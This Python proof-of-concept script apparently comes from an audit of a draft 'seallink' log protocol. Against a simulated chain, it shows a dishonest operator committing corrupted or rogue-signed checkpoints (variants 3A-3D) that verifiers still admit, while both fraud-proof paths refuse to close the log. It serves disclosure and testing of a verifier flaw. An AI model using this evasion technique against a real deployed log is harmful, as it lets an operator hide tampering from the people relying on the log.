#!/usr/bin/env python3
"""
PoC 03 — Surface 1 (Mode 4 invalid_checkpoint_chain Dead Zone between cp_next_raw_hex and structured cp_next):
Empirically demonstrates complete Mode 4 fraud proof evasion on a LIVE, CONTINUING 0x14 log
against unmodified v1.0.0-draft.20 (e28f381) with strict Draft 2020-12 JSON Schema validation enabled:

  3A. Dishonest operator commits cp_1 -> tx_2 (0x14 || SHA256(cp_2_bad)) -> cp_3 (validly signed):
      - cp_2_bad is 100% Draft 2020-12 schema-valid seallink-log-checkpoint/1 with corrupted
        prev_checkpoint_id, corrupted checkpoints_root, reset cumulative_entries_count=0,
        signed under a valid non-role BIP-340 keypair k_rogue (so SPEC-01 verify_wire_bytes
        passes, while link.<role> verification fails WIRE_SIGNATURE).
      - Cold verifiers calling verify_log_checkpoint(cp_3) ADMIT cp_3 (log stays live!).
      - Mode 4 cp_next_raw_hex on (cp_1, cp_2_bad_raw) REFUSES CHAIN_FRAME_INVALID because
        _verify_object_wire(raw_cp_b, expected_type='seallink-log-checkpoint/1') returns True!
      - Mode 4 structured cp_next on (cp_1, cp_2_bad) AND on (cp_2_bad, cp_3) BOTH REFUSE
        WIRE_SIGNATURE because _auth_cp requires a valid link.<role> signature!
      - Negative Controls: (i) wire/schema-invalid cp_2_raw closes log via cp_next_raw_hex;
        (ii) validly signed cp_2_bad closes log via structured cp_next!
  3B. Wrong log_id on schema-valid cp_2_bad (even signed with real link.<role>!) -> cp_3 valid:
      - Cold verify_log_checkpoint(cp_3) ADMITS cp_3, while BOTH Mode 4 branches REFUSE!
  3C. Validly signed cp_2 violating (batch_count == 0) <=> (batch_root == EMPTY_BATCH_ROOT) -> cp_3 valid:
      - Cold verify_log_checkpoint(cp_3) ADMITS cp_3, while BOTH Mode 4 branches REFUSE!
  3D. Handover variant (L1_term -> L2_tx1 committing rogue-signed schema-valid cp -> L2_cp2 valid):
      - Cold verify_log_checkpoint(L2_cp2) ADMITS L2_cp2, while BOTH Mode 4 branches REFUSE!
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

WORKTREE_TOOLS = str(Path(__file__).resolve().parents[2] / "tools")
sys.path.insert(0, WORKTREE_TOOLS)

import seallink_ref as sl
import seallink_verifier as sv

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
J_SCOPE = ("main", GENESIS)


def _h32(lbl: str) -> str:
    return sl.sha256(f"poc03-{lbl}".encode("utf-8")).hex()


def _bh(h: int) -> str:
    return sl.sha256(f"poc03-blk-{h}".encode("utf-8")).hex()


def _kp(lbl: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc03:{lbl}")
    return {"sk": sk, "xonly": sl.xonly_pubkey(sk), "comp": sl.compressed_pubkey(sk)}


def _spk_hex(pol: dict[str, Any]) -> str:
    return sl.compile_script_policy(pol)[0].hex()


def _add_tx(
    ch: dict[str, Any],
    txid: str,
    h: int,
    outputs: dict[str, Any],
    *,
    inputs: list[dict[str, Any]],
    opreturn_hex: str | None = None,
) -> None:
    bh = _bh(h)
    ch["blocks"][bh] = h
    outs = copy.deepcopy(outputs)
    if opreturn_hex is not None:
        outs["0"] = {"script_pubkey_hex": opreturn_hex, "value_sat": 0}
    tx: dict[str, Any] = {
        "block_hash": bh,
        "confirmed_height": h,
        "inputs": copy.deepcopy(inputs),
        "outputs": outs,
    }
    if opreturn_hex is not None:
        tx["opreturn_hex"] = opreturn_hex
    ch["txs"][txid] = tx


def _make_base_chain() -> dict[str, Any]:
    tip_h = 750000
    now = 1770000000
    ch: dict[str, Any] = {
        "best_header_height": tip_h,
        "blocks": {_bh(tip_h): tip_h},
        "clock_watermark": now - 10,
        "comparison_peers": [{"hash_at_tip": _bh(tip_h), "healthy": True, "height": tip_h}],
        "genesis": GENESIS,
        "in_ibd": False,
        "names": {},
        "network": "main",
        "node_reachable": True,
        "now": now,
        "observation_bracket": {
            "consistent": True,
            "end": {"hash": _bh(tip_h), "height": tip_h},
            "start": {"hash": _bh(tip_h), "height": tip_h},
        },
        "tip_first_sight": now - 60,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_height": tip_h,
        "txindex": True,
        "txs": {},
    }
    k_own = _kp("own")
    k_role = _kp("role")
    k_seal = _kp("seal")
    own_pol = {"kind": "key", "pk": k_own["comp"]}
    seal_pol = {"kind": "key", "pk": k_seal["comp"]}
    seal_spk = _spk_hex(seal_pol)
    iss_name = "id/dishonest-log"
    iss_reg = {"txid": _h32("reg"), "vout": 0}
    nrec = sv.make_name_history(
        iss_name, iss_reg, own_pol, {"link": {"notary": k_role["xonly"]}},
        first_height=748000, update_height=749000,
    )
    for u in nrec["updates"]:
        uh = int(u["confirmed_height"])
        ubh = _bh(uh)
        u["block_hash"] = ubh
        ch["blocks"][ubh] = uh
    ch["names"][iss_name] = nrec
    iss_pin = {
        "name": iss_name,
        "owner_policy": own_pol,
        "registration": iss_reg,
        "role_policy": {"m": 1, "pks": [k_role["xonly"]]},
    }
    fund_tx = _h32("fund")
    gen_tx = _h32("gen")
    _add_tx(ch, fund_tx, 749100, {"0": {"script_pubkey_hex": seal_spk}}, inputs=[sv.make_segwit_input(_h32("cb"), 0, witness_extra=[k_seal["comp"]], prevout_script_pubkey_hex=seal_spk)])
    _add_tx(ch, gen_tx, 749110, {"0": {"script_pubkey_hex": seal_spk}}, inputs=[sv.make_segwit_input(fund_tx, 0, witness_extra=[k_seal["comp"]], prevout_script_pubkey_hex=seal_spk)])
    gen_op = {"txid": gen_tx, "vout": 0}
    log_id = sl.compute_log_id("main", GENESIS, "notary", iss_name, iss_reg, gen_op)

    # Honest cp_1 (seq=1, batch_count=1)
    b1_root, _ = sl.build_log_batch_root([sl.log_entry_digest(0x01, _h32("item-1"))])
    cp1_p = {
        "batch_count": 1, "batch_root": b1_root, "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 1, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": gen_op, "issuer": iss_pin, "log_id": log_id, "network": "main",
        "next_log_policy": seal_pol, "next_log_vout": 1, "prev_log_outpoint": gen_op,
        "role": "notary", "seq": 1, "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    cp1_env = sl.sign_envelope(cp1_p, [k_role["sk"]])
    assert sv.validate_against_schema("schemas/log.schema.json#/$defs/LogCheckpoint", cp1_env, require_jsonschema=True) is None
    tx1 = _h32("tx1")
    ch["txs"][gen_tx]["outputs"]["0"]["spent_by_txid"] = tx1
    _add_tx(ch, tx1, 749200, {"1": {"script_pubkey_hex": seal_spk}}, inputs=[sv.make_segwit_input(gen_tx, 0, witness_extra=[k_seal["comp"]], prevout_script_pubkey_hex=seal_spk)], opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(cp1_env)).hex())

    return {
        "ch": ch, "k_role": k_role, "k_seal": k_seal, "iss_pin": iss_pin,
        "iss_name": iss_name, "iss_reg": iss_reg,
        "seal_pol": seal_pol, "seal_spk": seal_spk, "gen_op": gen_op,
        "log_id": log_id, "cp1_env": cp1_env, "cp1_p": cp1_p, "tx1": tx1,
    }


def _flip_sig_hex(env: dict[str, Any]) -> dict[str, Any]:
    out = copy.deepcopy(env)
    s = out["signatures"]["sigs"][0]["sig"]
    flipped = ("0" if s[0] != "0" else "1") + s[1:]
    out["signatures"]["sigs"][0]["sig"] = flipped
    return out


def main() -> None:
    assert sv.jsonschema_available(), "jsonschema MUST be available"
    v = sv.Tier1Verifier(enforce_schemas=True, require_jsonschema=True)
    fx = _make_base_chain()
    cp1_sid = sl.checkpoint_state_id(fx["cp1_p"])

    # =========================================================================
    # 3A: Signed with valid non-role keypair k_rogue + broken prev_checkpoint_id/checkpoints_root/cumulative_entries_count
    #     on cp_2_bad, continuing to validly signed cp_3!
    # =========================================================================
    ch_3a = copy.deepcopy(fx["ch"])
    k_rogue = _kp("rogue-signer")
    cp2_bad_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": _h32("bogus-checkpoints-root"),  # BROKEN RFC 9162 tree!
        "cumulative_entries_count": 0,  # BROKEN count (reset from 1 -> 0)!
        "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": fx["gen_op"], "issuer": fx["iss_pin"], "log_id": fx["log_id"],
        "network": "main", "next_log_policy": fx["seal_pol"], "next_log_vout": 1,
        "prev_checkpoint_id": _h32("bogus-prev-sid"),  # BROKEN state chain!
        "prev_log_outpoint": {"txid": fx["tx1"], "vout": 1},
        "role": "notary", "seq": 2, "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    cp2_bad_signed = sl.sign_envelope(cp2_bad_p, [fx["k_role"]["sk"]])
    cp2_bad_rogue = sl.sign_envelope(cp2_bad_p, [k_rogue["sk"]])
    assert sv.validate_against_schema("schemas/log.schema.json#/$defs/LogCheckpoint", cp2_bad_rogue, require_jsonschema=True) is None
    cp2_bad_raw = sl.jcs_encode(cp2_bad_rogue)
    tx2 = _h32("3a-tx2")
    tx3 = _h32("3a-tx3")
    ch_3a["txs"][fx["tx1"]]["outputs"]["1"]["spent_by_txid"] = tx2
    _add_tx(ch_3a, tx2, 749210, {"1": {"script_pubkey_hex": fx["seal_spk"], "spent_by_txid": tx3}}, inputs=[sv.make_segwit_input(fx["tx1"], 1, witness_extra=[fx["k_seal"]["comp"]], prevout_script_pubkey_hex=fx["seal_spk"])], opreturn_hex=sl.encode_opreturn(0x14, sl.sha256(cp2_bad_raw).hex()).hex())

    # Validly signed cp_3 continuing the live log!
    cp2_bad_sid = sl.checkpoint_state_id(cp2_bad_p)
    cp3_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": sl.rfc9162_mth([sl.ckpt_leaf(1, cp1_sid), sl.ckpt_leaf(2, cp2_bad_sid)]).hex(),
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": fx["gen_op"], "issuer": fx["iss_pin"], "log_id": fx["log_id"],
        "network": "main", "next_log_policy": fx["seal_pol"], "next_log_vout": 1,
        "prev_checkpoint_id": cp2_bad_sid,
        "prev_log_outpoint": {"txid": tx2, "vout": 1},
        "role": "notary", "seq": 3, "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    cp3_env = sl.sign_envelope(cp3_p, [fx["k_role"]["sk"]])
    assert sv.validate_against_schema("schemas/log.schema.json#/$defs/LogCheckpoint", cp3_env, require_jsonschema=True) is None
    _add_tx(ch_3a, tx3, 749220, {"1": {"script_pubkey_hex": fx["seal_spk"]}}, inputs=[sv.make_segwit_input(tx2, 1, witness_extra=[fx["k_seal"]["comp"]], prevout_script_pubkey_hex=fx["seal_spk"])], opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(cp3_env)).hex())

    # POSITIVE EXPLOIT 3A:
    # (1) Cold verifier ADMITS cp_3 — the corrupted log stays LIVE!
    r_3a_live = v.verify_log_checkpoint(cp3_env, tx3, sv.ChainView(ch_3a))
    # (2) Mode 4 cp_next_raw_hex on (cp_1, cp_2_bad_raw) REFUSES!
    f_3a_raw = {
        "cp_next_raw_hex": cp2_bad_raw.hex(), "cp_next_txid": tx2,
        "cp_prev": fx["cp1_env"], "cp_prev_txid": fx["tx1"],
        "fraud_mode": "invalid_checkpoint_chain", "genesis": GENESIS,
        "genesis_seal_outpoint": fx["gen_op"], "log_id": fx["log_id"],
        "network": "main", "role": "notary", "type": "seallink-log-fraud/1",
    }
    assert sv.validate_against_schema("schemas/log.schema.json#/$defs/LogFraudProof", f_3a_raw, require_jsonschema=True) is None
    j_3a = sv.FencedJournal(_h32("j-3a"), chain_scope=J_SCOPE)
    r_3a_raw = v.verify_log_fraud(f_3a_raw, sv.ChainView(ch_3a), journal=j_3a)
    # (3) Mode 4 structured on (cp_1, cp_2_bad_forged) REFUSES!
    f_3a_struct12 = {
        "cp_next": cp2_bad_rogue, "cp_next_txid": tx2,
        "cp_prev": fx["cp1_env"], "cp_prev_txid": fx["tx1"],
        "fraud_mode": "invalid_checkpoint_chain", "genesis": GENESIS,
        "genesis_seal_outpoint": fx["gen_op"], "log_id": fx["log_id"],
        "network": "main", "role": "notary", "type": "seallink-log-fraud/1",
    }
    assert sv.validate_against_schema("schemas/log.schema.json#/$defs/LogFraudProof", f_3a_struct12, require_jsonschema=True) is None
    r_3a_struct12 = v.verify_log_fraud(f_3a_struct12, sv.ChainView(ch_3a), journal=j_3a)
    # (4) Mode 4 structured on (cp_2_bad_forged, cp_3) REFUSES!
    f_3a_struct23 = {
        "cp_next": cp3_env, "cp_next_txid": tx3,
        "cp_prev": cp2_bad_rogue, "cp_prev_txid": tx2,
        "fraud_mode": "invalid_checkpoint_chain", "genesis": GENESIS,
        "genesis_seal_outpoint": fx["gen_op"], "log_id": fx["log_id"],
        "network": "main", "role": "notary", "type": "seallink-log-fraud/1",
    }
    assert sv.validate_against_schema("schemas/log.schema.json#/$defs/LogFraudProof", f_3a_struct23, require_jsonschema=True) is None
    r_3a_struct23 = v.verify_log_fraud(f_3a_struct23, sv.ChainView(ch_3a), journal=j_3a)
    cl_3a = j_3a.lookup_closure({"log_id": fx["log_id"], "role": "notary", "subject_kind": "log"})

    print(f"[3A EXPLOIT] Live cp_3={r_3a_live.verdict}; Mode4 raw={r_3a_raw.verdict}/{r_3a_raw.refusal_code}; Mode4 struct(1->2)={r_3a_struct12.verdict}/{r_3a_struct12.refusal_code}; Mode4 struct(2->3)={r_3a_struct23.verdict}/{r_3a_struct23.refusal_code}; LOG_COMPROMISED={cl_3a}")
    assert r_3a_live.verdict == "ADMIT"
    assert r_3a_raw.verdict == "REFUSE" and r_3a_raw.refusal_code == "CHAIN_FRAME_INVALID"
    assert r_3a_struct12.verdict == "REFUSE" and r_3a_struct12.refusal_code == "WIRE_SIGNATURE"
    assert r_3a_struct23.verdict == "REFUSE" and r_3a_struct23.refusal_code == "WIRE_SIGNATURE"
    assert cl_3a is None

    # NEGATIVE CONTROLS 3A:
    # Control (i): If cp_2_bad has a valid signature, Mode 4 structured closes L with LOG_COMPROMISED!
    ch_3a_c1 = copy.deepcopy(ch_3a)
    ch_3a_c1["txs"][tx2]["opreturn_hex"] = sl.encode_opreturn(0x14, sl.content_addr(cp2_bad_signed)).hex()
    ch_3a_c1["txs"][tx2]["outputs"]["0"]["script_pubkey_hex"] = ch_3a_c1["txs"][tx2]["opreturn_hex"]
    j_3a_c1 = sv.FencedJournal(_h32("j-3a-c1"), chain_scope=J_SCOPE)
    r_3a_c1 = v.verify_log_fraud({**f_3a_struct12, "cp_next": cp2_bad_signed}, sv.ChainView(ch_3a_c1), journal=j_3a_c1)
    # Control (ii): If cp_2_bad is wire-invalid (e.g. duplicate key), Mode 4 cp_next_raw_hex closes L with LOG_COMPROMISED!
    ch_3a_c2 = copy.deepcopy(ch_3a)
    bad_dup = b'{"a":1,"a":2}'
    ch_3a_c2["txs"][tx2]["opreturn_hex"] = sl.encode_opreturn(0x14, sl.sha256(bad_dup).hex()).hex()
    ch_3a_c2["txs"][tx2]["outputs"]["0"]["script_pubkey_hex"] = ch_3a_c2["txs"][tx2]["opreturn_hex"]
    j_3a_c2 = sv.FencedJournal(_h32("j-3a-c2"), chain_scope=J_SCOPE)
    r_3a_c2 = v.verify_log_fraud({**f_3a_raw, "cp_next_raw_hex": bad_dup.hex()}, sv.ChainView(ch_3a_c2), journal=j_3a_c2)
    print(f"[3A CONTROL] Valid-sig broken cp_2 -> {r_3a_c1.verdict} (LOG_COMPROMISED); Wire-invalid cp_2 -> {r_3a_c2.verdict} (LOG_COMPROMISED)")
    assert r_3a_c1.verdict == "ADMIT" and j_3a_c1.lookup_closure({"log_id": fx["log_id"], "role": "notary", "subject_kind": "log"}) is not None
    assert r_3a_c2.verdict == "ADMIT" and j_3a_c2.lookup_closure({"log_id": fx["log_id"], "role": "notary", "subject_kind": "log"}) is not None

    # =========================================================================
    # 3B: Wrong log_id on schema-valid cp_2_bad (EVEN WITH VALID SIGNATURE!) -> cp_3 valid!
    # =========================================================================
    ch_3b = copy.deepcopy(fx["ch"])
    cp2_wlid_p = {
        **cp2_bad_p,
        "log_id": _h32("wrong-log-id"),
    }
    cp2_wlid_env = sl.sign_envelope(cp2_wlid_p, [fx["k_role"]["sk"]])
    assert sv.validate_against_schema("schemas/log.schema.json#/$defs/LogCheckpoint", cp2_wlid_env, require_jsonschema=True) is None
    cp2_wlid_raw = sl.jcs_encode(cp2_wlid_env)
    tx2_b = _h32("3b-tx2")
    tx3_b = _h32("3b-tx3")
    ch_3b["txs"][fx["tx1"]]["outputs"]["1"]["spent_by_txid"] = tx2_b
    _add_tx(ch_3b, tx2_b, 749210, {"1": {"script_pubkey_hex": fx["seal_spk"], "spent_by_txid": tx3_b}}, inputs=[sv.make_segwit_input(fx["tx1"], 1, witness_extra=[fx["k_seal"]["comp"]], prevout_script_pubkey_hex=fx["seal_spk"])], opreturn_hex=sl.encode_opreturn(0x14, sl.sha256(cp2_wlid_raw).hex()).hex())
    cp3_b_p = {**cp3_p, "prev_log_outpoint": {"txid": tx2_b, "vout": 1}}
    cp3_b_env = sl.sign_envelope(cp3_b_p, [fx["k_role"]["sk"]])
    _add_tx(ch_3b, tx3_b, 749220, {"1": {"script_pubkey_hex": fx["seal_spk"]}}, inputs=[sv.make_segwit_input(tx2_b, 1, witness_extra=[fx["k_seal"]["comp"]], prevout_script_pubkey_hex=fx["seal_spk"])], opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(cp3_b_env)).hex())

    r_3b_live = v.verify_log_checkpoint(cp3_b_env, tx3_b, sv.ChainView(ch_3b))
    r_3b_raw = v.verify_log_fraud({**f_3a_raw, "cp_next_raw_hex": cp2_wlid_raw.hex(), "cp_next_txid": tx2_b}, sv.ChainView(ch_3b))
    r_3b_struct = v.verify_log_fraud({**f_3a_struct12, "cp_next": cp2_wlid_env, "cp_next_txid": tx2_b}, sv.ChainView(ch_3b))
    print(f"[3B EXPLOIT (wrong log_id)] Live cp_3={r_3b_live.verdict}; Mode4 raw={r_3b_raw.verdict}/{r_3b_raw.refusal_code}; Mode4 struct={r_3b_struct.verdict}/{r_3b_struct.refusal_code}")
    assert r_3b_live.verdict == "ADMIT"
    assert r_3b_raw.verdict == "REFUSE" and r_3b_raw.refusal_code == "CHAIN_FRAME_INVALID"
    assert r_3b_struct.verdict == "REFUSE" and r_3b_struct.refusal_code == "CHAIN_FRAME_INVALID"

    # =========================================================================
    # 3C: Validly signed cp_2 violating (batch_count==0) <=> (batch_root==EMPTY_BATCH_ROOT) -> cp_3 valid!
    # =========================================================================
    ch_3c = copy.deepcopy(fx["ch"])
    cp2_br_p = {
        "batch_count": 0,
        "batch_root": _h32("non-empty-batch-root-with-zero-count"),  # Violates verify_log_checkpoint L9952!
        "checkpoints_root": sl.ckpt_leaf(1, cp1_sid).hex(),
        "cumulative_entries_count": 1,
        "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": fx["gen_op"], "issuer": fx["iss_pin"], "log_id": fx["log_id"],
        "network": "main", "next_log_policy": fx["seal_pol"], "next_log_vout": 1,
        "prev_checkpoint_id": cp1_sid,
        "prev_log_outpoint": {"txid": fx["tx1"], "vout": 1},
        "role": "notary", "seq": 2, "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    cp2_br_env = sl.sign_envelope(cp2_br_p, [fx["k_role"]["sk"]])
    assert sv.validate_against_schema("schemas/log.schema.json#/$defs/LogCheckpoint", cp2_br_env, require_jsonschema=True) is None
    tx2_c = _h32("3c-tx2")
    tx3_c = _h32("3c-tx3")
    ch_3c["txs"][fx["tx1"]]["outputs"]["1"]["spent_by_txid"] = tx2_c
    _add_tx(ch_3c, tx2_c, 749210, {"1": {"script_pubkey_hex": fx["seal_spk"], "spent_by_txid": tx3_c}}, inputs=[sv.make_segwit_input(fx["tx1"], 1, witness_extra=[fx["k_seal"]["comp"]], prevout_script_pubkey_hex=fx["seal_spk"])], opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(cp2_br_env)).hex())
    cp2_br_sid = sl.checkpoint_state_id(cp2_br_p)
    cp3_c_p = {
        **cp3_p,
        "checkpoints_root": sl.rfc9162_mth([sl.ckpt_leaf(1, cp1_sid), sl.ckpt_leaf(2, cp2_br_sid)]).hex(),
        "cumulative_entries_count": 1,
        "prev_checkpoint_id": cp2_br_sid,
        "prev_log_outpoint": {"txid": tx2_c, "vout": 1},
    }
    cp3_c_env = sl.sign_envelope(cp3_c_p, [fx["k_role"]["sk"]])
    _add_tx(ch_3c, tx3_c, 749220, {"1": {"script_pubkey_hex": fx["seal_spk"]}}, inputs=[sv.make_segwit_input(tx2_c, 1, witness_extra=[fx["k_seal"]["comp"]], prevout_script_pubkey_hex=fx["seal_spk"])], opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(cp3_c_env)).hex())

    r_3c_cp2 = v.verify_log_checkpoint(cp2_br_env, tx2_c, sv.ChainView(ch_3c), is_head=False)
    r_3c_live = v.verify_log_checkpoint(cp3_c_env, tx3_c, sv.ChainView(ch_3c))
    r_3c_raw = v.verify_log_fraud({**f_3a_raw, "cp_next_raw_hex": sl.jcs_encode(cp2_br_env).hex(), "cp_next_txid": tx2_c}, sv.ChainView(ch_3c))
    r_3c_struct = v.verify_log_fraud({**f_3a_struct12, "cp_next": cp2_br_env, "cp_next_txid": tx2_c}, sv.ChainView(ch_3c))
    print(f"[3C EXPLOIT (batch_count==0, batch_root!=EMPTY)] cp_2 itself={r_3c_cp2.verdict}/{r_3c_cp2.refusal_code}; Live cp_3={r_3c_live.verdict}; Mode4 raw={r_3c_raw.verdict}/{r_3c_raw.refusal_code}; Mode4 struct={r_3c_struct.verdict}/{r_3c_struct.refusal_code}")
    assert r_3c_cp2.verdict == "REFUSE" and r_3c_cp2.refusal_code == "CHAIN_FRAME_INVALID"
    assert r_3c_live.verdict == "ADMIT"
    assert r_3c_raw.verdict == "REFUSE" and r_3c_raw.refusal_code == "CHAIN_FRAME_INVALID"
    assert r_3c_struct.verdict == "REFUSE" and r_3c_struct.refusal_code == "CHAIN_FRAME_INVALID"

    # =========================================================================
    # 3D: Handover variant (L1_term -> L2_tx1 rogue-signed schema-valid cp -> L2_cp2 valid!)
    # =========================================================================
    ch_3d = copy.deepcopy(fx["ch"])
    l1_term_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": sl.ckpt_leaf(1, cp1_sid).hex(),
        "cumulative_entries_count": 1, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": fx["gen_op"], "handover_next_policy": fx["seal_pol"], "handover_next_vout": 1,
        "issuer": fx["iss_pin"], "log_id": fx["log_id"], "network": "main",
        "prev_checkpoint_id": cp1_sid, "prev_log_outpoint": {"txid": fx["tx1"], "vout": 1},
        "role": "notary", "seq": 2, "terminal": True, "type": "seallink-log-checkpoint/1",
    }
    l1_term_env = sl.sign_envelope(l1_term_p, [fx["k_role"]["sk"]])
    assert sv.validate_against_schema("schemas/log.schema.json#/$defs/LogCheckpoint", l1_term_env, require_jsonschema=True) is None
    tx_l1_term = _h32("3d-l1-term")
    tx_l2_1 = _h32("3d-l2-1")
    tx_l2_2 = _h32("3d-l2-2")
    ch_3d["txs"][fx["tx1"]]["outputs"]["1"]["spent_by_txid"] = tx_l1_term
    _add_tx(ch_3d, tx_l1_term, 749210, {"1": {"script_pubkey_hex": fx["seal_spk"], "spent_by_txid": tx_l2_1}}, inputs=[sv.make_segwit_input(fx["tx1"], 1, witness_extra=[fx["k_seal"]["comp"]], prevout_script_pubkey_hex=fx["seal_spk"])], opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(l1_term_env)).hex())
    l2_gen = {"txid": tx_l1_term, "vout": 1}
    l2_id = sl.compute_log_id("main", GENESIS, "notary", fx["iss_name"], fx["iss_reg"], l2_gen, predecessor_log_id=fx["log_id"], predecessor_terminal_denials_root=sl.SMT_EMPTY_ROOT)
    # L2_cp1 is rogue-signed schema-valid checkpoint violating checkpoints_root + cumulative_entries_count!
    l2_cp1_bad_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": _h32("3d-bogus-croot"), "cumulative_entries_count": 999,
        "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS, "genesis_seal_outpoint": l2_gen,
        "issuer": fx["iss_pin"], "log_id": l2_id, "network": "main",
        "next_log_policy": fx["seal_pol"], "next_log_vout": 1,
        "predecessor_log_id": fx["log_id"], "predecessor_terminal_denials_root": sl.SMT_EMPTY_ROOT,
        "prev_log_outpoint": l2_gen, "role": "notary", "seq": 1, "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    l2_cp1_bad_rogue = sl.sign_envelope(l2_cp1_bad_p, [k_rogue["sk"]])
    assert sv.validate_against_schema("schemas/log.schema.json#/$defs/LogCheckpoint", l2_cp1_bad_rogue, require_jsonschema=True) is None
    l2_cp1_raw = sl.jcs_encode(l2_cp1_bad_rogue)
    _add_tx(ch_3d, tx_l2_1, 749220, {"1": {"script_pubkey_hex": fx["seal_spk"], "spent_by_txid": tx_l2_2}}, inputs=[sv.make_segwit_input(tx_l1_term, 1, witness_extra=[fx["k_seal"]["comp"]], prevout_script_pubkey_hex=fx["seal_spk"])], opreturn_hex=sl.encode_opreturn(0x14, sl.sha256(l2_cp1_raw).hex()).hex())
    l2_cp1_sid = sl.checkpoint_state_id(l2_cp1_bad_p)
    l2_cp2_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": sl.ckpt_leaf(1, l2_cp1_sid).hex(), "cumulative_entries_count": 999,
        "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS, "genesis_seal_outpoint": l2_gen,
        "issuer": fx["iss_pin"], "log_id": l2_id, "network": "main",
        "next_log_policy": fx["seal_pol"], "next_log_vout": 1, "predecessor_log_id": fx["log_id"],
        "prev_checkpoint_id": l2_cp1_sid, "prev_log_outpoint": {"txid": tx_l2_1, "vout": 1},
        "role": "notary", "seq": 2, "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    l2_cp2_env = sl.sign_envelope(l2_cp2_p, [fx["k_role"]["sk"]])
    _add_tx(ch_3d, tx_l2_2, 749230, {"1": {"script_pubkey_hex": fx["seal_spk"]}}, inputs=[sv.make_segwit_input(tx_l2_1, 1, witness_extra=[fx["k_seal"]["comp"]], prevout_script_pubkey_hex=fx["seal_spk"])], opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(l2_cp2_env)).hex())
    r_3d_live = v.verify_log_checkpoint(l2_cp2_env, tx_l2_2, sv.ChainView(ch_3d), predecessor_chain=[{"checkpoint": l1_term_env, "checkpoint_txid": tx_l1_term}])
    f_3d_raw = {
        "cp_next_raw_hex": l2_cp1_raw.hex(), "cp_next_txid": tx_l2_1,
        "cp_prev": l1_term_env, "cp_prev_txid": tx_l1_term,
        "fraud_mode": "invalid_checkpoint_chain", "genesis": GENESIS,
        "genesis_seal_outpoint": l2_gen, "log_id": l2_id, "network": "main",
        "predecessor_log_id": fx["log_id"], "role": "notary", "type": "seallink-log-fraud/1",
    }
    assert sv.validate_against_schema("schemas/log.schema.json#/$defs/LogFraudProof", f_3d_raw, require_jsonschema=True) is None
    r_3d_raw = v.verify_log_fraud(f_3d_raw, sv.ChainView(ch_3d))
    f_3d_s1 = {
        "cp_next": l2_cp1_bad_rogue, "cp_next_txid": tx_l2_1,
        "fraud_mode": "invalid_checkpoint_chain", "genesis": GENESIS,
        "genesis_seal_outpoint": l2_gen, "log_id": l2_id, "network": "main",
        "predecessor_chain": [{"checkpoint": l1_term_env, "checkpoint_txid": tx_l1_term}],
        "predecessor_log_id": fx["log_id"], "role": "notary", "type": "seallink-log-fraud/1",
    }
    assert sv.validate_against_schema("schemas/log.schema.json#/$defs/LogFraudProof", f_3d_s1, require_jsonschema=True) is None
    r_3d_s1 = v.verify_log_fraud(f_3d_s1, sv.ChainView(ch_3d))
    print(f"[3D EXPLOIT (handover L1->L2)] Live L2_cp2={r_3d_live.verdict}; Mode4 raw={r_3d_raw.verdict}/{r_3d_raw.refusal_code}; Mode4 struct(L2 seq=1)={r_3d_s1.verdict}/{r_3d_s1.refusal_code}")
    assert r_3d_live.verdict == "ADMIT"
    assert r_3d_raw.verdict == "REFUSE" and r_3d_raw.refusal_code == "CHAIN_FRAME_INVALID"
    assert r_3d_s1.verdict == "REFUSE" and r_3d_s1.refusal_code == "WIRE_SIGNATURE"

    print("ALL PoC 03 EXPLOITS & NEGATIVE CONTROLS PASSED!")


if __name__ == "__main__":
    main()
